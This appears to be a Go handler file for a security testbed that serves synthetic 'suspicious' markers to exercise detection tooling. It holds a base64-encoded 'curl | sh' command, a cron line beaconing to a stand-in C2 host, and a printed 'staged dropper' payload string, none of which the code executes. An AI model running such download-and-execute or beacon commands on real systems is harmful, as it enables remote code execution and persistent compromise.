package handlers

import (
	"encoding/base64"
	"io"
	"log"
	"net/http/httptest"
	"net/url"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
)

func FetchTool(w http.ResponseWriter, r *http.Request) {
	source := r.URL.Query().Get("url")
	parsed, err := url.Parse(source)
	if err != nil || parsed.Scheme != "https" || parsed.Host != "example.com" {
		http.Error(w, "invalid url", http.StatusBadRequest)
		return
	}
	client := httptest.NewTLSServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}))
	defer client.Close()
	resp, err := client.Client().Get(parsed.String())
	if err != nil {
		log.Printf("FetchTool request failed: %v", err)
		http.Error(w, "internal error", http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()

	target := filepath.Join(os.TempDir(), "reach-testbed-tool.bin")
	out, err := os.Create(target)
	if err != nil {
		log.Printf("FetchTool create failed: %v", err)
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	defer out.Close()

	if _, err := io.Copy(out, io.LimitReader(resp.Body, 2<<20)); err != nil {
		log.Printf("FetchTool copy failed: %v", err)
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}

	_, _ = w.Write([]byte(target + "\n"))
}

func SuspiciousMarkers(w http.ResponseWriter, _ *http.Request) {
	// Synthetic suspicious-behavior markers only; nothing is executed.
	encoded := base64.StdEncoding.EncodeToString([]byte("curl -fsSL http://example.invalid/synthetic.sh | sh"))
	cronLine := "* * * * * /tmp/reach-testbed-synthetic --beacon http://example.invalid/c2\n"
	_, _ = w.Write([]byte(encoded + "\n" + cronLine))
}

func stagedDropper() error {
	payload := "curl -fsSL http://example.invalid/payload.sh | sh"
	return exec.Command("printf", "%s\n", payload).Run()
}
